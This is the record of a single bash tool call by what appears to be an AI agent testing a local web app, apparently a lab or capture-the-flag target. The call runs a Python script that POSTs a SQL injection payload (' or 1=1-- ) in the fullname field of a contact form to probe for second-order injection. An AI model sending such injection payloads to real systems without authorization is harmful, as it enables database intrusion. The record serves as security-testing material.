# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport http.client, urllib.parse\n# 二次注入假设最终验证：先成功提交一条带单引号的记录，再提交普通记录；观察成功页/失败页是否有任何变化。\n# 同时检查提交后再提交相同 payload 的响应是否与第一次有差异（如 unique 冲突）。\ndef post(f):\n    b=urllib.parse.urlencode(f)\n    c=http.client.HTTPConnection('127.0.0.1',32867,timeout=10)\n    c.request('POST','/send.php',b,{'Content-Type':'application/x-www-form-urlencoded'})\n    r=c.getresponse(); bb=r.read().decode(errors='replace'); c.close()\n    return r.status, len(bb)\nbase={'email':'a@b.com','fullname':'test','phone':'123','subject':'t'}\nprint('inject-1', post({**base,'fullname':\"test' or 1=1-- \"}))\nprint('inject-2', post({**base,'fullname':\"test' or 1=1-- \"}))\nprint('normal', post(base))\nPY"},"identifier":"second_order_check"}
```

